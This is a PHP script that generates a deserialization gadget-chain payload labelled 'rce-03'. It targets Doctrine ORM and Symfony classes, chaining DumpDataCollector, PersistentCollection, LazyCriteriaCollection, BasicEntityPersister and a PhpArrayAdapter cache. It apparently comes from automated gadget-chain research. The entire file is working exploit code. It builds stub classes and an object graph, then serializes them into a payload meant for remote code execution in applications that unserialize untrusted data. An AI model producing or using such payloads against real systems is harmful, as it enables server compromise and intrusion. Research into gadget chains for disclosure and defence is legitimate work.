<?php
/**
 * PHP deserialization-chain payload generator
 * project: doctrine  chain: rce-03
 * chain: same `DumpDataCollector::__unserialize → different traversal: `PersistentCollection::offsetGet:423` -> `PersistentCollection::get:382` -> `AbstractLazyCollection::get:97` -> `LazyCriteriaCollection::initialize` -> `doInitialize:91` -> `BasicEntityPersister::loadCriteria` -> ... -> `PhpArrayAdapter →
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-03.php > payload.ser
 */

namespace Symfony\Component\HttpKernel\DataCollector {
#[\AllowDynamicProperties]
class DumpDataCollector {
    public $data;
}
}

namespace Doctrine\ORM {
#[\AllowDynamicProperties]
class PersistentCollection {
    public $collection;
    public $initialized;
}

#[\AllowDynamicProperties]
class LazyCriteriaCollection {
    public $initialized;
    public $count;
    public $entityPersister;
    public $criteria;
}

#[\AllowDynamicProperties]
class EntityManager {
    public $metadataFactory;
    public $expressionBuilder;
    public $closed;
    public $filterCollection;
    public $cache;
    public $conn;
    public $config;
}

#[\AllowDynamicProperties]
class Configuration {
    public $middlewares;
    public $resultCache;
    public $schemaAssetsFilter;
    public $autoCommit;
    public $schemaManagerFactory;
    public $attributes;
    public $identityGenerationPreferences;
}
}

namespace Doctrine\ORM\Persisters\Entity {
#[\AllowDynamicProperties]
class BasicEntityPersister {
    public $platform;
    public $queuedInserts;
    public $columnTypes;
    public $quotedColumns;
    public $quoteStrategy;
    public $currentPersisterContext;
    public $limitsHandlingContext;
    public $noLimitsContext;
    public $filterHash;
    public $em;
    public $class;
}

#[\AllowDynamicProperties]
class CachedPersisterContext {
    public $selectColumnListSql;
    public $selectJoinSql;
    public $sqlAliasCounter;
    public $sqlTableAliases;
    public $class;
    public $rsm;
    public $handlesLimits;
}
}

namespace Doctrine\DBAL\Platforms {
#[\AllowDynamicProperties]
class SQLitePlatform {
    public $doctrineTypeMapping;
    public $_keywords;
    public $unquotedIdentifierFolding;
}
}

namespace Doctrine\ORM\Mapping {
#[\AllowDynamicProperties]
class DefaultQuoteStrategy {
}

#[\AllowDynamicProperties]
class ClassMetadata {
    public $associationMappings;
    public $columnNames;
    public $fieldMappings;
    public $fieldNames;
    public $embeddedClasses;
    public $identifier;
    public $identifierPositions;
    public $isIdentifierComposite;
    public $name;
    public $namespace;
    public $table;
    public $rootEntityName;
}

#[\AllowDynamicProperties]
class ManyToOneAssociationMapping {
    public $fieldName;
    public $sourceEntity;
    public $targetEntity;
    public $joinColumns;
    public $joinColumnFieldNames;
    public $sourceToTargetKeyColumns;
    public $targetToSourceKeyColumns;
}

#[\AllowDynamicProperties]
class ClassMetadataFactory {
    public $cacheSalt;
    public $cache;
    public $loadedMetadata;
    public $initialized;
    public $reflectionService;
    public $proxyClassNameResolver;
    public $em;
    public $targetPlatform;
    public $driver;
    public $eventDispatcher;
    public $embeddablesActiveNesting;
}

#[\AllowDynamicProperties]
class FieldMapping {
    public $type;
    public $fieldName;
    public $columnName;
}

#[\AllowDynamicProperties]
class DefaultNamingStrategy {
}
}

namespace Doctrine\ORM\Query {
#[\AllowDynamicProperties]
class ResultSetMapping {
    public $isMixed;
    public $isSelect;
    public $aliasMap;
    public $partialAliases;
    public $relationMap;
    public $parentAliasMap;
    public $fieldMappings;
    public $columnAliasMappings;
    public $scalarMappings;
    public $enumMappings;
    public $typeMappings;
    public $entityMappings;
    public $metaMappings;
    public $columnOwnerMap;
    public $discriminatorColumns;
    public $indexByMap;
    public $declaringClasses;
    public $isIdentifierColumn;
    public $newObjectMappings;
    public $newObject;
    public $nestedNewObjectArguments;
    public $metadataParameterMapping;
    public $discriminatorParameters;
    public $nestedEntities;
}

#[\AllowDynamicProperties]
class FilterCollection {
    public $enabledFilters;
    public $filterHash;
    public $suspendedFilters;
    public $filtersState;
}
}

namespace Symfony\Component\Cache\Adapter {
#[\AllowDynamicProperties]
class PhpArrayAdapter {
    public $file;
    public $computing;
    public $pool;
}
}

namespace Symfony\Component\Cache\Messenger {
#[\AllowDynamicProperties]
class EarlyExpirationMessage {
    public $item;
    public $pool;
    public $callback;
}
}

namespace Symfony\Component\Cache {
#[\AllowDynamicProperties]
class CacheItem {
    public $key;
    public $value;
    public $isHit;
    public $expiry;
    public $metadata;
    public $newMetadata;
    public $innerItem;
    public $poolHash;
    public $isTaggable;
    public $clock;
}
}

namespace Doctrine\DBAL {
#[\AllowDynamicProperties]
class Connection {
    public $_conn;
    public $autoCommit;
    public $transactionNestingLevel;
    public $transactionIsolationLevel;
    public $platform;
    public $exceptionConverter;
    public $parser;
    public $isRollbackOnly;
}
}

namespace Doctrine\Common\Collections {
#[\AllowDynamicProperties]
class Criteria {
    public $orderings;
    public $firstResult;
    public $maxResults;
    public $expression;
}
}

namespace Doctrine\DBAL\Schema\Name {
enum UnquotedIdentifierFolding {
    // enum stub (real enum wins once loaded via bootstrap)
    case NONE;
}
}

namespace {
define('HUNT_ENUM_DEDUP', true);  // this chain: enums deduped by value (r:n)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/doctrine/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Symfony\\Component\\HttpKernel\\DataCollector\\DumpDataCollector'))->newInstanceWithoutConstructor();
$v1->__props = ["data"];
$v3 = (new \ReflectionClass('Doctrine\\ORM\\PersistentCollection'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00collection", "\x00*\x00initialized"];
$v4 = (new \ReflectionClass('Doctrine\\ORM\\LazyCriteriaCollection'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00*\x00initialized", "\x00Doctrine\\ORM\\LazyCriteriaCollection\x00count", "\x00*\x00entityPersister", "\x00*\x00criteria"];
setp($v4, "initialized", false);
setp($v4, "count", null);
$v7 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00platform", "\x00*\x00queuedInserts", "\x00*\x00columnTypes", "\x00*\x00quotedColumns", "\x00*\x00quoteStrategy", "\x00*\x00currentPersisterContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00limitsHandlingContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00noLimitsContext", "\x00Doctrine\\ORM\\Persisters\\Entity\\BasicEntityPersister\x00filterHash", "\x00*\x00em", "\x00*\x00class"];
$v8 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v8, "doctrineTypeMapping", null);
setp($v8, "_keywords", null);
$v11 = enum_of(\Doctrine\DBAL\Schema\Name\UnquotedIdentifierFolding::NONE);
setp($v8, "unquotedIdentifierFolding", $v11);
setp($v7, "platform", $v8);
setp($v7, "queuedInserts", []);
setp($v7, "columnTypes", []);
setp($v7, "quotedColumns", []);
$v15 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultQuoteStrategy'))->newInstanceWithoutConstructor();
$v15->__props = [];
setp($v7, "quoteStrategy", $v15);
$v16 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\CachedPersisterContext'))->newInstanceWithoutConstructor();
$v16->__props = ["selectColumnListSql", "selectJoinSql", "sqlAliasCounter", "sqlTableAliases", "class", "rsm", "handlesLimits"];
setp($v16, "selectColumnListSql", null);
setp($v16, "selectJoinSql", null);
setp($v16, "sqlAliasCounter", 0);
setp($v16, "sqlTableAliases", []);
$v21 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadata'))->newInstanceWithoutConstructor();
$v21->__props = ["associationMappings", "columnNames", "fieldMappings", "fieldNames", "embeddedClasses", "identifier", "identifierPositions", "isIdentifierComposite", "name", "namespace", "table", "rootEntityName"];
$v23 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ManyToOneAssociationMapping'))->newInstanceWithoutConstructor();
$v23->__props = ["fieldName", "sourceEntity", "targetEntity", "joinColumns", "joinColumnFieldNames", "sourceToTargetKeyColumns", "targetToSourceKeyColumns"];
setp($v23, "fieldName", "assoc");
setp($v23, "sourceEntity", "HuntRootEntity");
setp($v23, "targetEntity", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v23, "joinColumns", []);
setp($v23, "joinColumnFieldNames", []);
setp($v23, "sourceToTargetKeyColumns", []);
setp($v23, "targetToSourceKeyColumns", []);
setp($v21, "associationMappings", ["assoc" => $v23]);
setp($v21, "columnNames", []);
setp($v21, "fieldMappings", []);
setp($v21, "fieldNames", []);
setp($v21, "embeddedClasses", []);
setp($v21, "identifier", []);
setp($v21, "identifierPositions", []);
setp($v21, "isIdentifierComposite", false);
setp($v21, "name", "HuntRootEntity");
setp($v21, "namespace", null);
setp($v21, "table", ["name" => "hunt_root"]);
setp($v21, "rootEntityName", "HuntRootEntity");
setp($v16, "class", $v21);
$v43 = (new \ReflectionClass('Doctrine\\ORM\\Query\\ResultSetMapping'))->newInstanceWithoutConstructor();
$v43->__props = ["isMixed", "isSelect", "aliasMap", "partialAliases", "relationMap", "parentAliasMap", "fieldMappings", "columnAliasMappings", "scalarMappings", "enumMappings", "typeMappings", "entityMappings", "metaMappings", "columnOwnerMap", "discriminatorColumns", "indexByMap", "declaringClasses", "isIdentifierColumn", "newObjectMappings", "newObject", "nestedNewObjectArguments", "metadataParameterMapping", "discriminatorParameters", "nestedEntities"];
setp($v43, "isMixed", false);
setp($v43, "isSelect", true);
setp($v43, "aliasMap", []);
setp($v43, "partialAliases", []);
setp($v43, "relationMap", []);
setp($v43, "parentAliasMap", []);
setp($v43, "fieldMappings", []);
setp($v43, "columnAliasMappings", []);
setp($v43, "scalarMappings", []);
setp($v43, "enumMappings", []);
setp($v43, "typeMappings", []);
setp($v43, "entityMappings", []);
setp($v43, "metaMappings", []);
setp($v43, "columnOwnerMap", []);
setp($v43, "discriminatorColumns", []);
setp($v43, "indexByMap", []);
setp($v43, "declaringClasses", []);
setp($v43, "isIdentifierColumn", []);
setp($v43, "newObjectMappings", []);
setp($v43, "newObject", []);
setp($v43, "nestedNewObjectArguments", []);
setp($v43, "metadataParameterMapping", []);
setp($v43, "discriminatorParameters", []);
setp($v43, "nestedEntities", []);
setp($v16, "rsm", $v43);
setp($v16, "handlesLimits", false);
setp($v7, "currentPersisterContext", $v16);
$v69 = (new \ReflectionClass('Doctrine\\ORM\\Persisters\\Entity\\CachedPersisterContext'))->newInstanceWithoutConstructor();
$v69->__props = ["selectColumnListSql", "selectJoinSql", "sqlAliasCounter", "sqlTableAliases", "class", "rsm", "handlesLimits"];
setp($v69, "selectColumnListSql", null);
setp($v69, "selectJoinSql", null);
setp($v69, "sqlAliasCounter", 0);
setp($v69, "sqlTableAliases", []);
setp($v69, "class", $v21);
$v75 = (new \ReflectionClass('Doctrine\\ORM\\Query\\ResultSetMapping'))->newInstanceWithoutConstructor();
$v75->__props = ["isMixed", "isSelect", "aliasMap", "partialAliases", "relationMap", "parentAliasMap", "fieldMappings", "columnAliasMappings", "scalarMappings", "enumMappings", "typeMappings", "entityMappings", "metaMappings", "columnOwnerMap", "discriminatorColumns", "indexByMap", "declaringClasses", "isIdentifierColumn", "newObjectMappings", "newObject", "nestedNewObjectArguments", "metadataParameterMapping", "discriminatorParameters", "nestedEntities"];
setp($v75, "isMixed", false);
setp($v75, "isSelect", true);
setp($v75, "aliasMap", []);
setp($v75, "partialAliases", []);
setp($v75, "relationMap", []);
setp($v75, "parentAliasMap", []);
setp($v75, "fieldMappings", []);
setp($v75, "columnAliasMappings", []);
setp($v75, "scalarMappings", []);
setp($v75, "enumMappings", []);
setp($v75, "typeMappings", []);
setp($v75, "entityMappings", []);
setp($v75, "metaMappings", []);
setp($v75, "columnOwnerMap", []);
setp($v75, "discriminatorColumns", []);
setp($v75, "indexByMap", []);
setp($v75, "declaringClasses", []);
setp($v75, "isIdentifierColumn", []);
setp($v75, "newObjectMappings", []);
setp($v75, "newObject", []);
setp($v75, "nestedNewObjectArguments", []);
setp($v75, "metadataParameterMapping", []);
setp($v75, "discriminatorParameters", []);
setp($v75, "nestedEntities", []);
setp($v69, "rsm", $v75);
setp($v69, "handlesLimits", true);
setp($v7, "limitsHandlingContext", $v69);
setp($v7, "noLimitsContext", $v16);
setp($v7, "filterHash", null);
$v103 = (new \ReflectionClass('Doctrine\\ORM\\EntityManager'))->newInstanceWithoutConstructor();
$v103->__props = ["\x00Doctrine\\ORM\\EntityManager\x00metadataFactory", "\x00Doctrine\\ORM\\EntityManager\x00expressionBuilder", "\x00Doctrine\\ORM\\EntityManager\x00closed", "\x00Doctrine\\ORM\\EntityManager\x00filterCollection", "\x00Doctrine\\ORM\\EntityManager\x00cache", "\x00Doctrine\\ORM\\EntityManager\x00conn", "\x00Doctrine\\ORM\\EntityManager\x00config"];
$v104 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadataFactory'))->newInstanceWithoutConstructor();
$v104->__props = ["\x00*\x00cacheSalt", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00cache", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00loadedMetadata", "\x00*\x00initialized", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00reflectionService", "\x00Doctrine\\Persistence\\Mapping\\AbstractClassMetadataFactory\x00proxyClassNameResolver", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00em", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00targetPlatform", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00driver", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00eventDispatcher", "\x00Doctrine\\ORM\\Mapping\\ClassMetadataFactory\x00embeddablesActiveNesting"];
setp($v104, "cacheSalt", "__CLASSMETADATA__");
$v106 = (new \ReflectionClass('Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter'))->newInstanceWithoutConstructor();
$v106->__props = ["\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00file", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00computing", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00pool"];
setp($v106, "file", "/data/phpggc-hunt/projects/doctrine/exh/tmp/rce-03-fixture.php");
setp($v106, "computing", []);
$v109 = (new \ReflectionClass('Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage'))->newInstanceWithoutConstructor();
$v109->__props = ["\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00item", "\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00pool", "\x00Symfony\\Component\\Cache\\Messenger\\EarlyExpirationMessage\x00callback"];
$v110 = (new \ReflectionClass('Symfony\\Component\\Cache\\CacheItem'))->newInstanceWithoutConstructor();
$v110->__props = ["\x00*\x00key", "\x00*\x00value", "\x00*\x00isHit", "\x00*\x00expiry", "\x00*\x00metadata", "\x00*\x00newMetadata", "\x00*\x00innerItem", "\x00*\x00poolHash", "\x00*\x00isTaggable", "\x00*\x00clock"];
setp($v110, "key", "k");
$v112 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\ClassMetadata'))->newInstanceWithoutConstructor();
$v112->__props = ["associationMappings", "columnNames", "fieldMappings", "fieldNames", "embeddedClasses", "identifier", "identifierPositions", "isIdentifierComposite", "name", "namespace", "rootEntityName"];
setp($v112, "associationMappings", []);
setp($v112, "columnNames", []);
$v116 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\FieldMapping'))->newInstanceWithoutConstructor();
$v116->__props = ["type", "fieldName", "columnName"];
setp($v116, "type", "string");
setp($v116, "fieldName", "columnOwnerMap");
setp($v116, "columnName", "HUNTCOL");
setp($v112, "fieldMappings", ["columnOwnerMap" => $v116]);
setp($v112, "fieldNames", []);
setp($v112, "embeddedClasses", []);
setp($v112, "identifier", []);
setp($v112, "identifierPositions", []);
setp($v112, "isIdentifierComposite", false);
setp($v112, "name", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v112, "namespace", null);
setp($v112, "rootEntityName", "Doctrine\\ORM\\Query\\ResultSetMappingBuilder");
setp($v110, "value", $v112);
setp($v110, "isHit", true);
setp($v110, "expiry", null);
setp($v110, "metadata", []);
setp($v110, "newMetadata", []);
setp($v110, "innerItem", null);
setp($v110, "poolHash", null);
setp($v110, "isTaggable", false);
setp($v110, "clock", null);
setp($v109, "item", $v110);
setp($v109, "pool", "p");
setp($v109, "callback", "c");
setp($v106, "pool", $v109);
setp($v104, "cache", $v106);
setp($v104, "loadedMetadata", []);
setp($v104, "initialized", false);
setp($v104, "reflectionService", null);
setp($v104, "proxyClassNameResolver", null);
$v142 = (new \ReflectionClass('Doctrine\\ORM\\EntityManager'))->newInstanceWithoutConstructor();
$v142->__props = ["\x00Doctrine\\ORM\\EntityManager\x00metadataFactory", "\x00Doctrine\\ORM\\EntityManager\x00expressionBuilder", "\x00Doctrine\\ORM\\EntityManager\x00closed", "\x00Doctrine\\ORM\\EntityManager\x00filterCollection", "\x00Doctrine\\ORM\\EntityManager\x00cache", "\x00Doctrine\\ORM\\EntityManager\x00conn", "\x00Doctrine\\ORM\\EntityManager\x00config"];
setp($v142, "metadataFactory", $v104);
setp($v142, "expressionBuilder", null);
setp($v142, "closed", false);
$v146 = (new \ReflectionClass('Doctrine\\ORM\\Query\\FilterCollection'))->newInstanceWithoutConstructor();
$v146->__props = ["\x00Doctrine\\ORM\\Query\\FilterCollection\x00enabledFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filterHash", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00suspendedFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filtersState"];
setp($v146, "enabledFilters", []);
setp($v146, "filterHash", "");
setp($v146, "suspendedFilters", []);
setp($v146, "filtersState", 1);
setp($v142, "filterCollection", $v146);
setp($v142, "cache", null);
$v152 = (new \ReflectionClass('Doctrine\\DBAL\\Connection'))->newInstanceWithoutConstructor();
$v152->__props = ["\x00*\x00_conn", "\x00Doctrine\\DBAL\\Connection\x00autoCommit", "\x00Doctrine\\DBAL\\Connection\x00transactionNestingLevel", "\x00Doctrine\\DBAL\\Connection\x00transactionIsolationLevel", "\x00Doctrine\\DBAL\\Connection\x00platform", "\x00Doctrine\\DBAL\\Connection\x00exceptionConverter", "\x00Doctrine\\DBAL\\Connection\x00parser", "\x00Doctrine\\DBAL\\Connection\x00isRollbackOnly"];
setp($v152, "_conn", null);
setp($v152, "autoCommit", true);
setp($v152, "transactionNestingLevel", 0);
setp($v152, "transactionIsolationLevel", null);
$v157 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v157->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v157, "doctrineTypeMapping", null);
setp($v157, "_keywords", null);
setp($v157, "unquotedIdentifierFolding", $v11);
setp($v152, "platform", $v157);
setp($v152, "exceptionConverter", null);
setp($v152, "parser", null);
setp($v152, "isRollbackOnly", false);
setp($v142, "conn", $v152);
$v164 = (new \ReflectionClass('Doctrine\\ORM\\Configuration'))->newInstanceWithoutConstructor();
$v164->__props = ["\x00Doctrine\\DBAL\\Configuration\x00middlewares", "\x00Doctrine\\DBAL\\Configuration\x00resultCache", "\x00*\x00schemaAssetsFilter", "\x00*\x00autoCommit", "\x00Doctrine\\DBAL\\Configuration\x00schemaManagerFactory", "\x00*\x00attributes", "\x00Doctrine\\ORM\\Configuration\x00identityGenerationPreferences"];
setp($v164, "middlewares", []);
setp($v164, "resultCache", null);
setp($v164, "schemaAssetsFilter", null);
setp($v164, "autoCommit", true);
setp($v164, "schemaManagerFactory", null);
$v171 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultNamingStrategy'))->newInstanceWithoutConstructor();
$v171->__props = [];
setp($v164, "attributes", ["namingStrategy" => $v171, "typedFieldMapper" => null]);
setp($v164, "identityGenerationPreferences", []);
setp($v142, "config", $v164);
setp($v104, "em", $v142);
setp($v104, "targetPlatform", null);
setp($v104, "driver", null);
setp($v104, "eventDispatcher", null);
setp($v104, "embeddablesActiveNesting", []);
setp($v103, "metadataFactory", $v104);
setp($v103, "expressionBuilder", null);
setp($v103, "closed", false);
$v180 = (new \ReflectionClass('Doctrine\\ORM\\Query\\FilterCollection'))->newInstanceWithoutConstructor();
$v180->__props = ["\x00Doctrine\\ORM\\Query\\FilterCollection\x00enabledFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filterHash", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00suspendedFilters", "\x00Doctrine\\ORM\\Query\\FilterCollection\x00filtersState"];
setp($v180, "enabledFilters", []);
setp($v180, "filterHash", "");
setp($v180, "suspendedFilters", []);
setp($v180, "filtersState", 1);
setp($v103, "filterCollection", $v180);
setp($v103, "cache", null);
$v186 = (new \ReflectionClass('Doctrine\\DBAL\\Connection'))->newInstanceWithoutConstructor();
$v186->__props = ["\x00*\x00_conn", "\x00Doctrine\\DBAL\\Connection\x00autoCommit", "\x00Doctrine\\DBAL\\Connection\x00transactionNestingLevel", "\x00Doctrine\\DBAL\\Connection\x00transactionIsolationLevel", "\x00Doctrine\\DBAL\\Connection\x00platform", "\x00Doctrine\\DBAL\\Connection\x00exceptionConverter", "\x00Doctrine\\DBAL\\Connection\x00parser", "\x00Doctrine\\DBAL\\Connection\x00isRollbackOnly"];
setp($v186, "_conn", null);
setp($v186, "autoCommit", true);
setp($v186, "transactionNestingLevel", 0);
setp($v186, "transactionIsolationLevel", null);
$v191 = (new \ReflectionClass('Doctrine\\DBAL\\Platforms\\SQLitePlatform'))->newInstanceWithoutConstructor();
$v191->__props = ["\x00*\x00doctrineTypeMapping", "\x00*\x00_keywords", "\x00Doctrine\\DBAL\\Platforms\\AbstractPlatform\x00unquotedIdentifierFolding"];
setp($v191, "doctrineTypeMapping", null);
setp($v191, "_keywords", null);
setp($v191, "unquotedIdentifierFolding", $v11);
setp($v186, "platform", $v191);
setp($v186, "exceptionConverter", null);
setp($v186, "parser", null);
setp($v186, "isRollbackOnly", false);
setp($v103, "conn", $v186);
$v198 = (new \ReflectionClass('Doctrine\\ORM\\Configuration'))->newInstanceWithoutConstructor();
$v198->__props = ["\x00Doctrine\\DBAL\\Configuration\x00middlewares", "\x00Doctrine\\DBAL\\Configuration\x00resultCache", "\x00*\x00schemaAssetsFilter", "\x00*\x00autoCommit", "\x00Doctrine\\DBAL\\Configuration\x00schemaManagerFactory", "\x00*\x00attributes", "\x00Doctrine\\ORM\\Configuration\x00identityGenerationPreferences"];
setp($v198, "middlewares", []);
setp($v198, "resultCache", null);
setp($v198, "schemaAssetsFilter", null);
setp($v198, "autoCommit", true);
setp($v198, "schemaManagerFactory", null);
$v205 = (new \ReflectionClass('Doctrine\\ORM\\Mapping\\DefaultNamingStrategy'))->newInstanceWithoutConstructor();
$v205->__props = [];
setp($v198, "attributes", ["namingStrategy" => $v205, "typedFieldMapper" => null]);
setp($v198, "identityGenerationPreferences", []);
setp($v103, "config", $v198);
setp($v7, "em", $v103);
setp($v7, "class", $v21);
setp($v4, "entityPersister", $v7);
$v209 = (new \ReflectionClass('Doctrine\\Common\\Collections\\Criteria'))->newInstanceWithoutConstructor();
$v209->__props = ["\x00Doctrine\\Common\\Collections\\Criteria\x00orderings", "\x00Doctrine\\Common\\Collections\\Criteria\x00firstResult", "\x00Doctrine\\Common\\Collections\\Criteria\x00maxResults", "\x00Doctrine\\Common\\Collections\\Criteria\x00expression"];
setp($v209, "orderings", []);
setp($v209, "firstResult", 0);
setp($v209, "maxResults", null);
setp($v209, "expression", null);
setp($v4, "criteria", $v209);
setp($v3, "collection", $v4);
setp($v3, "initialized", true);
setp($v1, "data", [0 => $v3, 1 => false, 2 => null, 3 => false, 4 => "UTF-8"]);

echo hunt_ws($v1);
}
